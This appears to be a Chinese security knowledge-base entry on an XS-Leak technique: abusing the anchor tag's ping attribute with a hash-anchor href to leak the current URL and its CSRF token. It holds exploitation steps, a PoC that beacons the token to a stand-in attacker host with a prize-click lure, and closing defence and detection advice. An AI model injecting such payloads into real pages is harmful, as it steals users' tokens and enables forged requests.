---
id: web-generic-xs-leaks-anchor-ping-attribute-url-leak
title: a 标签 ping 属性泄露当前 URL：hash 锚点点击触发 Ping-To/Ping-From 带出 CSRF token
type: scenario
domain: web
path: web/generic/xs-leaks
technique: anchor-ping-attribute-url-leak
tags:
- xs-leaks
- ping
- anchor
- url-leak
- csrf-token
- referrer
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1225
  verified_at: '2026-12-14T06:51:36+08:00'
  notes: 已对照原文全文与3张图核对：a 标签 ping 属性在点击时发送 Ping-From/Ping-To、hash 锚点不刷新页面仍触发 ping、跨域 Ping-From 可能丢失但 Ping-To 可带出当前 URL+hash、no-referrer 绕过均与原文一致；CSP connect-src 边界为合理补充；原文无回连截图，confidence medium 合理
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-anchor-ping-attribute-url-leak/
draft: false
kb_aliases:
- ping 属性泄露
- Ping-To / Ping-From
- a ping 带出 token
- no-referrer 绕过
- hash 锚点 ping
- 点击行为跟踪滥用
---

## 一句话结论

在存在 HTML 注入（可插入 `<a>`）且页面 URL 携带 CSRF token 等敏感参数时，给链接加上 `ping="https://attacker/"` 并让 `href` 指向 hash 锚点（如 `#ping-leak`）：受害者点击后浏览器会向 ping 地址发送 POST 请求，携带 `Ping-From`（当前页面 URL）与 `Ping-To`（链接目标解析后的 URL）；hash 锚点不刷新页面、不改变地址栏，但 ping 仍会发出，从而在不依赖 Referer、绕过 no-referrer 的情况下把当前 URL（含 token）带出。

## 原理

- `<a ping="...">` 是 HTML 的点击跟踪特性：用户点击链接时，浏览器向 ping URL 发送 `POST` 请求，请求头包含 `Ping-From`（发起页面 URL）和 `Ping-To`（链接目标的绝对 URL）。
- `href="#anchor"` 是页内锚点，解析后的目标 URL 就是"当前页面 URL + hash"，因此 `Ping-To` 会包含当前 URL 的查询串（含 token）和 hash；锚点点击本身不刷新页面、不产生导航流量。
- 即使目标站点对 `<a>` 跳转加了 no-referrer 或经过脱敏跳转，`ping` 是独立的请求头通道，不依赖 Referer；跨域场景下 `Ping-From` 可能被省略，但 `Ping-To` 仍可带出解析后的目标 URL。
- 与 A 标签 Referer 外带相比，ping 的优势是：hash 锚点不破坏现有 URL/页面状态，且不受 no-referrer 影响。

## 触发条件

- 存在允许 `<a>` 标签及 `ping` 属性的 HTML 注入点（脚本被过滤也可）。
- 页面 URL（查询串）中含 CSRF token 或其它敏感参数。
- 受害者使用支持 ping 属性的浏览器并点击链接。
- CSP 未限制 `connect-src`（ping 请求受 connect-src 约束的浏览器上会被拦截，需实测）。

## 利用步骤

1. 确认注入点允许 `<a>` 且属性未被过滤（`ping`、`href`）。
2. 注入 `<a href="#ping-leak" ping="https://attacker.example/">点击领奖</a>`；`href` 用 hash 锚点，点击后页面不跳转。
3. 诱导受害者点击；攻击者服务器收到 POST，读取 `Ping-To`/`Ping-From` 头中的 URL。
4. 从 URL 查询串中提取 CSRF token，用于构造后续 CSRF 请求或读取敏感参数。
5. 若 ping 被 CSP/浏览器拦截，改用其它 XS-Leak 通道（帧计数、CSS 选择器等）。

## PoC

```html
<!-- 页面 URL：https://target.example/index?token=csrf-xxxx1234 -->
<a href="#ping-leak" ping="https://attacker.example/">click me</a>
```

```http
POST / HTTP/1.1
Host: attacker.example
Ping-From: https://target.example/index?token=csrf-xxxx1234
Ping-To: https://target.example/index?token=csrf-xxxx1234#ping-leak
Content-Length: 0
```

## 变体与关联

- 变体：`href` 直接指向攻击者页面可同时带走 `Ping-To`（攻击者 URL），但会真正跳转；hash 锚点更适合"不破坏现有 URL"的隐蔽外带。
- 变体：多个 ping URL（空格分隔）可同时回连多个收集端；结合短链/重定向可隐藏收集地址。
- 关联：[[web-generic-csrf-html-injection-form-attribute-hijack-token-exfil]]（同为 HTML 注入下无脚本获取 token 的前端技巧，走表单属性通道）；[[web-generic-xs-leaks-css-attribute-selector-exfil]]（CSS 选择器侧信道逐字符外带）。
- 边界：依赖浏览器对 ping 的实现与 CSP `connect-src`；原文未给出目标站点的实际回连截图，confidence 定为 medium。

## 检测与防御

- 防御：HTML 注入白名单禁止 `ping` 属性；CSP 设置 `connect-src` 限制外连；敏感 token 不放 URL 查询串，改用表单隐藏字段/请求头。
- 检测：用户内容中出现带外部域名的 `ping=` 属性；安全设备侧观察来自浏览器、带 `Ping-To`/`Ping-From` 头的异常 POST；URL 中 token 的跨源回连日志。
